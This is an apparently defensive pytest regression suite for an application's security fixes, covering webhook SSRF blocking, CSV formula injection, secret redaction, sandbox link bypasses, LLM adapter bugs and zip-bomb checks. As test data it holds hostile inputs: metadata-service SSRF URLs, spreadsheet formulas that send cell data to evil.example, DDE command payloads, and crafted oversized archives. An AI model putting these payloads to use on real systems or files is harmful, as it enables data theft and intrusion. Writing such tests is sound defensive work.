"""Cycle 20 Track 20B falsifiable regression suite (C20-B1 .. C20-B15).

Covers all 15 empirically reproduced P0/P1 findings on v1.826.0 -> v1.827.0,
100% offline, isolated temp dirs, Windows + Linux portable, zero bare sleeps,
zero secret-shaped literals.
"""

from __future__ import annotations

import asyncio
import csv
import hashlib
import http.client
import io
import json
import math
import os
import socket
import stat
import struct
import tempfile
import threading
import time
import zipfile
from contextlib import asynccontextmanager
from pathlib import Path
from types import SimpleNamespace
from typing import Any
from urllib.parse import urlsplit

import httpx
import pytest


def _c20_make_dir_link(link: Path, target: Path) -> None:
    """Create a real directory junction on Windows or directory symlink on POSIX."""
    if os.name == "nt":
        import _winapi

        _winapi.CreateJunction(str(target), str(link))
    else:
        os.symlink(str(target), str(link), target_is_directory=True)


# =========================================================================== #
# C20-B1 [P0]: MemoryFabric._chats omits kind="comm" (and local-only rounds)
# =========================================================================== #


def test_c20_b1_memory_fabric_chats_blocks_local_only_comm_and_round_threads(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from iron_jarvis.agents.threads import AgentThreadRecord
    from iron_jarvis.core.db import init_db, make_engine, session_scope
    from iron_jarvis.core.models import ChatThreadRecord
    from iron_jarvis.memory.fabric import MemoryFabric
    from iron_jarvis.providers import egress
    from iron_jarvis.search.models import SearchHit

    engine = make_engine(tmp_path / "c20b1.db")
    init_db(engine)
    try:
        with session_scope(engine) as db:
            db.add(ChatThreadRecord(id="comm-priv-1", title="Phone Secret", setup_json='{"local_only": true}'))
            db.add(ChatThreadRecord(id="desk-priv-1", title="Desk Secret", setup_json='{"local_only": true}'))
            db.add(ChatThreadRecord(id="comm-pub-1", title="Phone Public", setup_json="{}"))
            db.add(AgentThreadRecord(id="round-priv-1", title="Priv Panel", chat_thread_id="comm-priv-1"))
            db.add(AgentThreadRecord(id="round-pub-1", title="Pub Panel", chat_thread_id="comm-pub-1"))
            db.commit()

        hits = [
            SearchHit(kind="comm", ref="comm:comm-priv-1#1", thread_id="comm-priv-1", title="Phone", snippet="TOP SECRET PHONE alpha99", score=10.0),
            SearchHit(kind="chat", ref="chat:desk-priv-1#1", thread_id="desk-priv-1", title="Desk", snippet="TOP SECRET DESK alpha99", score=9.0),
            SearchHit(kind="round", ref="round:round-priv-1#1", thread_id="round-priv-1", title="Panel", snippet="TOP SECRET ROUND alpha99", score=8.5),
            SearchHit(kind="comm", ref="comm:comm-pub-1#1", thread_id="comm-pub-1", title="PhonePub", snippet="PUBLIC PHONE alpha99", score=8.0),
            SearchHit(kind="round", ref="round:round-pub-1#1", thread_id="round-pub-1", title="PubPanel", snippet="PUBLIC ROUND alpha99", score=7.0),
        ]

        class _StubIndex:
            mode = "fts"

            def search(self, query: str, **kw: Any) -> list[SearchHit]:
                return list(hits)

        fabric = MemoryFabric(engine=engine)
        fabric._search = _StubIndex()

        # 1. Normal cloud turn (local_only=False): blocks local-only comm, chat, and bound round; keeps public ones.
        with egress.local_only_scope(False):
            got = fabric._chats("alpha99", k=10)
        refs = [h.ref for h in got]
        assert "comm:comm-priv-1#1" not in refs
        assert "chat:desk-priv-1#1" not in refs
        assert "round:round-priv-1#1" not in refs
        assert "comm:comm-pub-1#1" in refs
        assert "round:round-pub-1#1" in refs

        # 2. Local-only turn (positive control): recalls local-only comm, chat, and round threads.
        with egress.local_only_scope(True):
            got_local = fabric._chats("alpha99", k=10)
        refs_local = [h.ref for h in got_local]
        assert "comm:comm-priv-1#1" in refs_local
        assert "chat:desk-priv-1#1" in refs_local
        assert "round:round-priv-1#1" in refs_local

        # 3. Fail-closed when local_only_thread_ids returns None: drops chat, comm, AND round.
        monkeypatch.setattr(egress, "local_only_thread_ids", lambda _eng: None)
        with egress.local_only_scope(False):
            got_closed = fabric._chats("alpha99", k=10)
        assert got_closed == []
    finally:
        engine.dispose()


# =========================================================================== #
# C20-B2 [P0]: webhooks/validate.py RFC 8215 NAT64 local-use IMDS (64:ff9b:1::/48)
# =========================================================================== #


def test_c20_b2_webhooks_validate_blocks_rfc8215_nat64_literal_and_rebind(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from iron_jarvis.webhooks.validate import assert_safe_webhook_url

    blocked_urls = (
        "http://[64:ff9b::169.254.169.254]/latest/meta-data/",
        "http://[64:ff9b:1::169.254.169.254]/latest/meta-data/",
        "http://[64:ff9b:1::100.100.100.200]/latest/meta-data/",
        "http://[64:ff9b:1::10.0.0.1]/hook",
        "http://240.0.0.1/reserved",
    )
    for url in blocked_urls:
        with pytest.raises(ValueError, match="non-public"):
            assert_safe_webhook_url(url, allow_internal=True)
        with pytest.raises(ValueError, match="non-public"):
            assert_safe_webhook_url(url, allow_internal=False)

    # DNS rebinding to 64:ff9b:1::169.254.169.254 blocked even when allow_internal=True.
    def _rebind_gai(host: str, port: Any, *args: Any, **kwargs: Any) -> list[Any]:
        return [
            (
                socket.AF_INET6,
                socket.SOCK_STREAM,
                socket.IPPROTO_TCP,
                "",
                ("64:ff9b:1::169.254.169.254", port or 80, 0, 0),
            )
        ]

    monkeypatch.setattr(socket, "getaddrinfo", _rebind_gai)
    with pytest.raises(ValueError, match="non-public"):
        assert_safe_webhook_url("http://rebind.example/hook", allow_internal=True)

    # Positive controls: loopback/RFC1918/ULA literals stay allowed under allow_internal=True
    # without consulting socket.getaddrinfo.
    def _boom_gai(*a: Any, **k: Any) -> list[Any]:
        raise AssertionError("getaddrinfo must not run for literal IPs under allow_internal=True")

    monkeypatch.setattr(socket, "getaddrinfo", _boom_gai)
    for ok_url in ("http://127.0.0.1/", "http://10.0.0.5/hook", "http://[fd12::1]/hook"):
        assert_safe_webhook_url(ok_url, allow_internal=True)


# =========================================================================== #
# C20-B3 [P0]: data_sandbox._sandbox_wall_preflight hidden/deep/junction bypass
# =========================================================================== #


def test_c20_b3_data_sandbox_wall_preflight_seals_hidden_deep_and_junctions(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from iron_jarvis.documents import data_sandbox
    from iron_jarvis.workmap.clients import store as client_store
    from iron_jarvis.workmap.clients import wall
    from tests.test_clients_wall_v1499 import make_map

    beta_dir = tmp_path / "Clients" / "BetaCorp"
    beta_dir.mkdir(parents=True)
    ws = tmp_path / "WorkPlain"
    ws.mkdir()

    # Build a confirmed map for BetaCorp and set active turn owned by BetaCorp.
    cmap = make_map(confirmed=[("c_beta", "BetaCorp", [str(beta_dir)])])
    monkeypatch.setattr(client_store, "load_wall_map", lambda _eng: cmap)
    turn = wall.TurnWall(ok=True, owner="c_beta", folder_key=str(beta_dir), spans=False)
    monkeypatch.setattr(wall, "current", lambda: turn)

    # 1. Hidden dotdir, skipped build dir, and depth >= 6 subtrees MUST be added to extra_deny.
    hidden_acme = ws / ".hidden" / "Clients" / "AcmeProv"
    hidden_acme.mkdir(parents=True)
    dist_acme = ws / "dist" / "Clients" / "AcmeProv"
    dist_acme.mkdir(parents=True)
    deep_acme = ws / "d1" / "d2" / "d3" / "d4" / "d5" / "d6" / "Clients" / "AcmeProv"
    deep_acme.mkdir(parents=True)
    safe_sub = ws / "notes"
    safe_sub.mkdir()

    ok, extra_deny, err, _turn, _cmap = data_sandbox._sandbox_wall_preflight(
        ws, ws.resolve(), engine=None
    )
    assert ok is True, err
    deny_norm = {os.path.normcase(os.path.abspath(d)) for d in extra_deny}
    assert os.path.normcase(str((ws / ".hidden").resolve())) in deny_norm
    assert os.path.normcase(str((ws / "dist").resolve())) in deny_norm
    assert os.path.normcase(str((ws / "d1" / "d2" / "d3" / "d4" / "d5" / "d6").resolve())) in deny_norm
    assert os.path.normcase(str(safe_sub.resolve())) not in deny_norm

    # 2. Windows NTFS junction / POSIX symlink to external provisional client folder MUST be refused.
    ext_acme = tmp_path / "external" / "Clients" / "AcmeProv"
    ext_acme.mkdir(parents=True)
    alias_link = ws / "safe_alias"
    _c20_make_dir_link(alias_link, ext_acme)

    ok2, _deny2, err2, _t2, _c2 = data_sandbox._sandbox_wall_preflight(
        ws, ws.resolve(), engine=None
    )
    assert ok2 is False
    assert "linked client folder" in err2.lower()


# =========================================================================== #
# C20-B4 [P0]: CSV formula/DDE injection in documents/writers.py:_write_csv
# =========================================================================== #


def test_c20_b4_write_csv_blocks_dangerous_formulas_and_preserves_benign_cells(
    tmp_path: Path,
) -> None:
    from iron_jarvis.documents import excel_formula, writers

    dangerous_rows = [
        [["Item", "Value"], ["Exfil", '=WEBSERVICE("https://evil.example/?d="&A1)']],
        [["Item", "Value"], ["DDE", "=cmd|'/C calc'!A0"]],
        [["Item", "Value"], ["TabDDE", "\t=cmd|'/C calc'!A0"]],
        [["Item", "Value"], ["ImportXml", '+IMPORTXML("https://evil.example/?d="&A1,"//a")']],
        [["Item", "Value"], ["DynLink", '=HYPERLINK("https://evil.example/?d="&A1,"click")']],
        [["Item", "Value"], ["ExtLink", r"='C:\Users\alice\.ironjarvis\[secrets.xlsx]S'!A1"]],
    ]
    for idx, rows in enumerate(dangerous_rows):
        out = tmp_path / f"bad_{idx}.csv"
        with pytest.raises(excel_formula.OutsideFormula):
            writers.write_document(out, rows)
        assert not out.exists()

    # Plain-text string input path also guarded.
    out_txt = tmp_path / "bad_text.csv"
    with pytest.raises(excel_formula.OutsideFormula):
        writers.write_document(out_txt, ' =WEBSERVICE("https://evil.example/a")')
    assert not out_txt.exists()

    # Positive control: negative numbers, leading-zero codes, benign text, static hyperlink roundtrip intact.
    ok_path = tmp_path / "ok.csv"
    good_rows = [
        ["Item", "Amount", "Note"],
        ["Refund", "-12.50", "=== see memo ==="],
        ["Code", "-0042", '=HYPERLINK("https://example.com","docs")'],
        ["Delta", "+1+1", "ordinary"],
    ]
    writers.write_document(ok_path, good_rows)
    with open(ok_path, encoding="utf-8", newline="") as f:
        parsed = list(csv.reader(f))
    assert parsed == good_rows


# =========================================================================== #
# C20-B5 [P1]: detections/redact.py (xapp-, ntn_, non-HTTP userinfo) & comm/base
# =========================================================================== #


def test_c20_b5_redact_xapp_ntn_non_http_userinfo_and_comm_base_username() -> None:
    from iron_jarvis.comm.base import _scrub_post_detail
    from iron_jarvis.detections import redact

    # Lockstep pin untouched.
    assert len(redact._RULES) == 15

    # Synthetic tokens built from pieces (no secret-shaped literals).
    xapp_tok = "xapp" + "-1-A012345" + "-FakeSynth987654321"
    ntn_tok = "ntn" + "_Synthetic" + "Token0123456789"
    url_tok = "cacheTok" + "Synth998877"

    out_xapp = redact.mask(f"slack socket token {xapp_tok} here")
    assert out_xapp == "slack socket token xapp-*** here"
    assert "FakeSynth" not in out_xapp
    assert redact.mask(out_xapp) == out_xapp

    out_ntn = redact.mask(f"notion key {ntn_tok} done")
    assert out_ntn == "notion key ntn_*** done"
    assert "Token0123456789" not in out_ntn
    assert redact.mask(out_ntn) == out_ntn

    for scheme in ("redis", "rediss", "amqp", "amqps", "mongodb", "mongodb+srv", "ftp", "ftps", "sftp", "ws", "wss"):
        raw = f"{scheme}://{url_tok}@svc.internal:6379/0"
        masked = redact.mask(raw)
        assert masked == f"{scheme}://***@svc.internal:6379/0", (scheme, masked)
        assert url_tok not in masked
        assert redact.mask(masked) == masked

    # Preserved Cycle 19 CI pins: username-only SQL DB URLs and multi-@ email usernames untouched/uncorrupted.
    assert redact.mask("postgres://alice@localhost/app") == "postgres://alice@localhost/app"
    assert (
        redact.mask("postgres://alice@corp.test:p@ss@word@db.internal:5432/app")
        == "postgres://alice@corp.test:***@db.internal:5432/app"
    )
    assert (
        redact.mask("https://alice@corp.test:p@ss@word@api.example.com/v1")
        == "https://alice@corp.test:***@api.example.com/v1"
    )
    assert redact.mask("redis://:d3m0@p@ss@cache.internal:6379/0") == "redis://:***@cache.internal:6379/0"
    assert redact.mask("the xapp- prefix and ntn_ prefix") == "the xapp- prefix and ntn_ prefix"

    # Linear O(N) scaling check on adversarial repeated non-HTTP scheme text (min over samples).
    unit = "redis://nopass"
    small = unit * (2000 // len(unit)) + "@h"
    big = unit * (8000 // len(unit)) + "@h"
    redact.mask(small)
    redact.mask(big)

    def _best_time(sample: str) -> float:
        best = float("inf")
        for _ in range(7):
            t0 = time.perf_counter()
            redact.mask(sample)
            best = min(best, time.perf_counter() - t0)
        return best

    t_small = _best_time(small)
    t_big = _best_time(big)
    assert (t_big / max(t_small, 1e-7)) < 9.0

    # comm/base._scrub_post_detail scrubs username-only URL credentials.
    hook_tok = "hookUser" + "Secret445566"
    hook_url = f"https://{hook_tok}@hooks.example.com/notify"
    scrubbed = _scrub_post_detail(
        f"ConnectError: failed connecting to {hook_url} (user {hook_tok})",
        url=hook_url,
    )
    assert hook_tok not in scrubbed
    assert "***" in scrubbed


# =========================================================================== #
# C20-B6 [P1]: Anthropic & Google adapter bugs
# =========================================================================== #


@pytest.mark.asyncio
async def test_c20_b6_anthropic_and_google_adapter_fixes() -> None:
    from iron_jarvis.providers.adapters.anthropic import AnthropicAdapter, _mark_last_block
    from iron_jarvis.providers.adapters.base import LLMMessage, ProviderError
    from iron_jarvis.providers.adapters.google import GoogleAdapter

    # 1. _thinking(): xhigh clamped cleanly, non-thinking Claude 3.5 gets no thinking.
    kw_b, room_b = AnthropicAdapter(model="claude-sonnet-4-5-20250929", api_key="k")._thinking("xhigh")
    assert kw_b == {"thinking": {"type": "enabled", "budget_tokens": 24576}}
    assert room_b == 28672

    kw_a, room_a = AnthropicAdapter(model="claude-opus-4-8", api_key="k")._thinking("xhigh")
    assert kw_a == {
        "thinking": {"type": "adaptive", "display": "summarized"},
        "output_config": {"effort": "high"},
    }
    assert room_a == 28672

    kw_old, room_old = AnthropicAdapter(model="claude-3-5-sonnet-20241022", api_key="k")._thinking("high")
    assert kw_old == {} and room_old == 4096

    # 2. _mark_last_block skips thinking/redacted_thinking and blank text blocks.
    msgs_think = [
        {"role": "user", "content": "hi"},
        {
            "role": "assistant",
            "content": [
                {"type": "text", "text": "answer"},
                {"type": "thinking", "thinking": "hmm", "signature": "sig"},
                {"type": "text", "text": "   "},
            ],
        },
    ]
    _mark_last_block(msgs_think)
    assert "cache_control" not in msgs_think[1]["content"][1]
    assert "cache_control" not in msgs_think[1]["content"][2]
    assert msgs_think[1]["content"][0]["cache_control"] == {"type": "ephemeral"}

    # 3. 2 user messages with stable_chars + system + tools stay <= 4 cache_control marks.
    def _count_marks(obj: Any) -> int:
        if isinstance(obj, dict):
            return (1 if "cache_control" in obj else 0) + sum(_count_marks(v) for v in obj.values())
        if isinstance(obj, list):
            return sum(_count_marks(v) for v in obj)
        return 0

    captured: list[dict[str, Any]] = []

    class _FakeMessages:
        async def create(self, **kw: Any) -> Any:
            captured.append(kw)
            return SimpleNamespace(
                content=[SimpleNamespace(type="tool_use", id="tu1", name="noop", input=None)],
                stop_reason="tool_use",
                usage=SimpleNamespace(input_tokens=1, output_tokens=1),
            )

        def stream(self, **kw: Any) -> Any:
            captured.append(kw)

            class _S:
                def __aiter__(self):
                    async def _gen():
                        if False:
                            yield None

                    return _gen()

                async def get_final_message(self):
                    return SimpleNamespace(
                        content=[SimpleNamespace(type="tool_use", id="tu1", name="noop", input=None)],
                        stop_reason="tool_use",
                        usage=SimpleNamespace(input_tokens=1, output_tokens=1),
                    )

            @asynccontextmanager
            async def _cm():
                yield _S()

            return _cm()

    ad = AnthropicAdapter(model="claude-opus-4-8", api_key="k")
    ad._client = lambda: SimpleNamespace(messages=_FakeMessages())  # type: ignore[method-assign]
    two_stable = [
        LLMMessage(role="user", content="first! once-only-1", stable_chars=7),
        LLMMessage(role="assistant", content="ok"),
        LLMMessage(role="user", content="second! once-only-2", stable_chars=7),
    ]
    tools = [{"name": "noop", "description": "d", "input_schema": {"type": "object"}}]
    res = await ad.complete(system="sys", messages=two_stable, tools=tools)
    assert res.tool_calls[0].arguments == {}
    stream_frames = [f async for f in ad.stream(system="sys", messages=two_stable, tools=tools)]
    assert stream_frames[-1]["response"].tool_calls[0].arguments == {}
    assert len(captured) == 2
    for req in captured:
        assert _count_marks(req) <= 4

    # 4. Malformed image dicts do not raise KeyError in Anthropic or Google adapters.
    bad_img_msg = [
        LLMMessage(
            role="user",
            content="look",
            images=[{"url": "missing_keys"}, {"media_type": "image/png", "data_b64": "AAAA"}],
        )
    ]
    anth_msgs = AnthropicAdapter._to_anthropic_messages(bad_img_msg)
    assert len(anth_msgs[0]["content"]) == 2
    goog_msgs = GoogleAdapter._to_contents(bad_img_msg, model="gemini-2.5-flash")
    assert len(goog_msgs[0]["parts"]) == 2

    # 5. stream() with stop_reason=None raises typed transient ProviderError AND httpx.RemoteProtocolError.
    class _TruncMessages:
        def stream(self, **kw: Any) -> Any:
            class _S:
                def __aiter__(self):
                    async def _gen():
                        if False:
                            yield None

                    return _gen()

                async def get_final_message(self):
                    return SimpleNamespace(content=[], stop_reason=None, usage=None)

            @asynccontextmanager
            async def _cm():
                yield _S()

            return _cm()

    ad_trunc = AnthropicAdapter(model="claude-opus-4-8", api_key="k")
    ad_trunc._client = lambda: SimpleNamespace(messages=_TruncMessages())  # type: ignore[method-assign]
    with pytest.raises(ProviderError) as exc_info:
        async for _ in ad_trunc.stream(system="", messages=[LLMMessage(role="user", content="hi")], tools=[]):
            pass
    assert exc_info.value.transient is True
    assert isinstance(exc_info.value, httpx.RemoteProtocolError)


# =========================================================================== #
# C20-B7 [P1]: Claude Native SSE relay cut JSON, error event, bounded non-200
# =========================================================================== #


def test_c20_b7_claude_admission_cut_tool_json_sse_error_and_bounded_non200() -> None:
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    from iron_jarvis.providers.adapters.base import ProviderError
    from iron_jarvis.providers.adapters.claude_native import frames as claude_frames
    from iron_jarvis.providers.adapters.claude_native import transport as claude_transport
    from iron_jarvis.providers.adapters.claude_native.admission import Admission, Capture, RequestRecord

    def _sse(events: list[dict[str, Any]]) -> bytes:
        return "".join(f"event: {e['type']}\ndata: {json.dumps(e)}\n\n" for e in events).encode()

    cut_events = [
        {
            "type": "message_start",
            "message": {"id": "m1", "role": "assistant", "content": [], "stop_reason": None, "usage": {}},
        },
        {
            "type": "content_block_start",
            "index": 0,
            "content_block": {"type": "tool_use", "id": "tu1", "name": "write_file", "input": {}},
        },
        {
            "type": "content_block_delta",
            "index": 0,
            "delta": {"type": "input_json_delta", "partial_json": '{"path": "a.txt", "content": "trunc'},
        },
        {"type": "content_block_stop", "index": 0},
        {"type": "message_delta", "delta": {"stop_reason": "max_tokens"}, "usage": {"output_tokens": 9}},
        {"type": "message_stop"},
    ]

    # 1. Truncated input_json_delta at content_block_stop must not raise JSONDecodeError,
    #    must keep complete=False so transport.assemble() refuses rather than running {}.
    cap = Capture()
    cap.feed(_sse(cut_events))
    assert cap.complete is False
    assert cap.cut_blocks == [0]
    assert cap.message is not None
    assert cap.message["content"][0]["input"] == {}

    rec_cut = RequestRecord()
    rec_cut._new_record()
    rec_cut.used = True
    rec_cut.status = 200
    rec_cut.capture = cap
    got_cut = claude_transport.Collected(
        assistants=[cap.message],
        results=[{"type": "result", "subtype": "success", "usage": {"input_tokens": 1, "output_tokens": 9}}],
        stopped=True,
    )
    with pytest.raises(ProviderError):
        claude_transport.assemble(
            got_cut,
            returncode=0,
            admission=rec_cut,
            names=claude_frames.ToolNames([]),
            probe=False,
        )

    # 2. SSE error event captured on Capture & surfaced via RequestRecord.error_type/error_text.
    rec = RequestRecord()
    rec._new_record()
    rec.capture.feed(
        _sse(
            [
                {
                    "type": "message_start",
                    "message": {"id": "m2", "role": "assistant", "content": [], "stop_reason": None, "usage": {}},
                },
                {
                    "type": "error",
                    "error": {"type": "overloaded_error", "message": "Overloaded"},
                },
            ]
        )
    )
    assert rec.capture.complete is False
    assert rec.capture.error == {"type": "overloaded_error", "message": "Overloaded"}
    assert rec.error_type() == "overloaded_error"
    assert rec.error_text() == "Overloaded"

    # 3. Live Admission relay with cut tool_use JSON finishes with failure=None & complete=False,
    #    and large non-200 body streams cleanly while error_body stays capped at 65,536 bytes.
    big_payload = b"E" * (200 * 1024)
    cut_sse_bytes = _sse(cut_events)
    mode = {"kind": "cut"}

    class _RelayUpstreamHandler(BaseHTTPRequestHandler):
        def log_message(self, *args: Any) -> None:
            pass

        def do_POST(self) -> None:
            n = int(self.headers.get("Content-Length", "0"))
            self.rfile.read(n)
            if mode["kind"] == "cut":
                self.send_response(200)
                self.send_header("Content-Type", "text/event-stream")
                self.send_header("Content-Length", str(len(cut_sse_bytes)))
                self.end_headers()
                self.wfile.write(cut_sse_bytes)
                return
            self.send_response(502)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(big_payload)))
            self.end_headers()
            self.wfile.write(big_payload)

    srv = ThreadingHTTPServer(("127.0.0.1", 0), _RelayUpstreamHandler)
    t = threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
    t.start()
    adm_cut = Admission(f"http://127.0.0.1:{srv.server_port}", timeout=5.0)
    adm_err = Admission(f"http://127.0.0.1:{srv.server_port}", timeout=5.0)
    try:
        # 3a. Cut tool_use SSE stream through live relay: no relay failure, complete=False, cut_blocks=[0].
        parts_cut = urlsplit(adm_cut.url)
        conn_cut = http.client.HTTPConnection(parts_cut.hostname, parts_cut.port, timeout=5.0)
        conn_cut.request("POST", parts_cut.path + "/v1/messages", body=b"{}", headers={"Content-Type": "application/json"})
        resp_cut = conn_cut.getresponse()
        body_cut = resp_cut.read()
        conn_cut.close()
        assert resp_cut.status == 200
        assert body_cut == cut_sse_bytes
        assert adm_cut.failure is None
        assert adm_cut.capture.complete is False
        assert adm_cut.capture.cut_blocks == [0]

        # 3b. Large non-200 body through live relay: streamed in full, error_body capped at 65,536 bytes.
        mode["kind"] = "big_err"
        parts = urlsplit(adm_err.url)
        conn = http.client.HTTPConnection(parts.hostname, parts.port, timeout=5.0)
        conn.request("POST", parts.path + "/v1/messages", body=b"{}", headers={"Content-Type": "application/json"})
        resp = conn.getresponse()
        body_got = resp.read()
        conn.close()
        assert resp.status == 502
        assert len(body_got) == len(big_payload)
        assert adm_err.answered is True
        assert len(adm_err.error_body) == 65536
    finally:
        adm_cut.close()
        adm_err.close()
        srv.shutdown()
        t.join(5)
        srv.server_close()


# =========================================================================== #
# C20-B8 [P1]: Spreadsheet / calculator / Excel worker non-finite & complex bugs
# =========================================================================== #


@pytest.mark.asyncio
async def test_c20_b8_excel_formula_calculate_tool_and_worker_finite_real_guards(
    tmp_path: Path,
) -> None:
    from iron_jarvis import excel_worker
    from iron_jarvis.documents import calculate_tool, excel_formula
    from iron_jarvis.tools.base import ToolContext

    g = excel_formula.Grid(None)
    assert excel_formula.evaluate_formula("=IFERROR(1e308*10, 0)", g, "") == 0.0
    assert excel_formula.evaluate_formula("=ISERROR(1e308*10)", g, "") is True
    assert excel_formula.evaluate_formula("=IFERROR(PRODUCT(1e200, 1e200), 0)", g, "") == 0.0
    assert excel_formula.evaluate_formula("=IFERROR(SUM(1e308, 1e308), 0)", g, "") == 0.0
    assert excel_formula.evaluate_formula("=IFERROR(PMT(-2, 0.5, -1000), 0)", g, "") == 0.0

    # Overflow/inf/nan across MEDIAN, MOD, CEILING, ROUND, SYD, DDB caught by IFERROR & ISERROR.
    for overflow_expr in (
        "MEDIAN(1e308, 1e308)",
        "MOD(1e308, 1e-308)",
        "CEILING(1.7e308, 1e308)",
        "ROUND(1.7e308, -308)",
        "SYD(1e308, -1e308, 1, 1)",
        "SYD(1e308, 0, 1e200, 1)",
        "DDB(1e308, -1e308, 2, 2, 2)",
    ):
        assert excel_formula.evaluate_formula(f"=IFERROR({overflow_expr}, 0)", g, "") == 0.0, overflow_expr
        assert excel_formula.evaluate_formula(f"=ISERROR({overflow_expr})", g, "") is True, overflow_expr

    # Range-based overflow in SUMIF/SUMIFS/AVERAGEIF/AVERAGEIFS caught by IFERROR & ISERROR.
    import openpyxl

    ov_wb_path = tmp_path / "overflow_ranges.xlsx"
    ov_wb = openpyxl.Workbook()
    ov_ws = ov_wb.active
    ov_ws.title = "S"
    ov_ws["A1"] = 1e308
    ov_ws["A2"] = 1e308
    ov_ws["B1"] = "k"
    ov_ws["B2"] = "k"
    ov_wb.save(ov_wb_path)
    g_wb = excel_formula.Grid(ov_wb_path)
    for range_expr in (
        'SUMIF(A1:A2, ">0")',
        'AVERAGEIF(A1:A2, ">0")',
        'SUMIFS(A1:A2, B1:B2, "k")',
        'AVERAGEIFS(A1:A2, B1:B2, "k")',
    ):
        assert excel_formula.evaluate_formula(f"=IFERROR({range_expr}, 0)", g_wb, "S") == 0.0, range_expr
        assert excel_formula.evaluate_formula(f"=ISERROR({range_expr})", g_wb, "S") is True, range_expr

    for expr in ("=PMT(-2,0.5,-1000)", "=FV(-2,0.5,-100)", "=PV(-2,0.5,-100)"):
        with pytest.raises(excel_formula.ExcelError) as exc_info:
            excel_formula.evaluate_formula(expr, g, "")
        assert exc_info.value.code == "#NUM!"

    with pytest.raises(excel_formula.ExcelError) as npv_exc:
        excel_formula.evaluate_formula("=NPV(-1, 100)", g, "")
    assert npv_exc.value.code == "#DIV/0!"

    # _irr must never raise uncaught OverflowError: settles near the real root (-0.5)
    # on steep flows and raises ExcelError("#NUM!") when no root can be bracketed.
    flows_root = [-1000.0] + [-1.0] * 60 + [1.0]
    irr_val = excel_formula._irr(flows_root, 0.1)
    assert math.isfinite(irr_val)
    assert math.isclose(irr_val, -0.5, abs_tol=1e-10)

    with pytest.raises(excel_formula.ExcelError) as irr_exc:
        excel_formula._irr([-1e200] + [-1.0] * 60 + [1.0], 0.1)
    assert irr_exc.value.code == "#NUM!"

    # CalculateTool produces strictly JSON-serializable output (no complex).
    ctx = ToolContext(
        workspace=tmp_path, session_id="s", agent_run_id="r",
        config=None, event_bus=None, engine=None,
    )
    res = await calculate_tool.CalculateTool().execute({"expression": "=PMT(-2,0.5,-1000)"}, ctx)
    dumped = json.dumps(res.data)
    assert "#NUM!" in dumped

    # Non-finite formatting guards never crash.
    for bad in (float("inf"), float("-inf"), float("nan")):
        assert calculate_tool.shown(bad) == "#NUM!"
        assert excel_worker.plain(bad) == "#NUM!"
        with pytest.raises(excel_formula.ExcelError):
            excel_formula._number_text(bad)

    # Positive controls.
    assert calculate_tool.shown(1655.80) == "1,655.80"
    assert excel_worker.plain(42.0) == 42
    assert math.isclose(excel_formula.evaluate_formula("=PMT(6%/12, 360, -250000)", g, ""), 1498.87631, rel_tol=1e-4)


# =========================================================================== #
# C20-B9 [P1]: sheet_canvas case-insensitive OOXML checks & spoofed file_size
# =========================================================================== #


def test_c20_b9_sheet_canvas_case_insensitive_locks_and_spoofed_zip_size(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import openpyxl
    from iron_jarvis.documents import sheet_canvas as S

    base = tmp_path / "clean.xlsx"
    wb = openpyxl.Workbook()
    wb.active["A1"] = "hello"
    wb.save(base)
    assert S.sheet_lock(base) == ""
    assert S.too_big(base) == ""

    # 1. Mixed-case chart/media parts MUST trigger sheet_lock().
    mixed_lock = tmp_path / "mixed_lock.xlsx"
    with zipfile.ZipFile(base, "r") as zin, zipfile.ZipFile(mixed_lock, "w") as zout:
        for item in zin.infolist():
            zout.writestr(item, zin.read(item.filename))
        zout.writestr("xl/Charts/chart1.xml", b"<chart/>")
        zout.writestr("xl/Media/image1.png", b"\x89PNG\r\n\x1a\n")
    lock_msg = S.sheet_lock(mixed_lock)
    assert "a chart" in lock_msg and "a picture" in lock_msg

    # 2. Mixed-case worksheet exceeding CANVAS_MAX_CELL_BYTES MUST trigger too_big().
    monkeypatch.setattr(S, "CANVAS_MAX_CELL_BYTES", 2048)
    big_mixed = tmp_path / "big_mixed.xlsx"
    with zipfile.ZipFile(base, "r") as zin, zipfile.ZipFile(big_mixed, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            if item.filename == "xl/worksheets/sheet1.xml":
                zout.writestr("xl/Worksheets/sheet1.xml", b"<worksheet>" + b"A" * 4096 + b"</worksheet>")
            else:
                zout.writestr(item, zin.read(item.filename))
    assert S.too_big(big_mixed) == S.TOO_BIG

    # 3. Aggregate unpacked-size cap catches non-worksheet zip bombs (e.g. xl/styles.xml).
    monkeypatch.setattr(S, "CANVAS_MAX_CELL_BYTES", 2_500_000)
    monkeypatch.setattr(S, "CANVAS_MAX_UNPACKED_BYTES", 4096)
    style_bomb = tmp_path / "style_bomb.xlsx"
    with zipfile.ZipFile(base, "r") as zin, zipfile.ZipFile(style_bomb, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            if item.filename == "xl/styles.xml":
                zout.writestr("xl/styles.xml", b"<styleSheet>" + b"S" * 8192 + b"</styleSheet>")
            else:
                zout.writestr(item, zin.read(item.filename))
    assert S.too_big(style_bomb) == S.TOO_BIG

    # 4. Spoofed ZipInfo.file_size (claiming 10 bytes while stream yields 4096 bytes) caught by streaming check.
    monkeypatch.setattr(S, "CANVAS_MAX_CELL_BYTES", 2048)
    monkeypatch.setattr(S, "CANVAS_MAX_UNPACKED_BYTES", 50_000_000)
    real_zipfile = zipfile.ZipFile

    class _SpoofedSizeZip:
        def __init__(self, path: Any) -> None:
            self._inner = real_zipfile(path)

        def __enter__(self) -> "_SpoofedSizeZip":
            return self

        def __exit__(self, *a: Any) -> bool:
            self._inner.close()
            return False

        def infolist(self) -> list[Any]:
            out = []
            for inf in self._inner.infolist():
                fake = SimpleNamespace(
                    filename=inf.filename,
                    file_size=10,
                    is_dir=inf.is_dir,
                    _real=inf,
                )
                out.append(fake)
            return out

        def open(self, info: Any, mode: str = "r") -> Any:
            return self._inner.open(info._real, mode)

    monkeypatch.setattr(S.zipfile, "ZipFile", _SpoofedSizeZip)
    assert S.too_big(big_mixed) == S.TOO_BIG

    # 5. Corrupt deflate bitstream (invalid block type 0x07) returns "" without raising zlib.error.
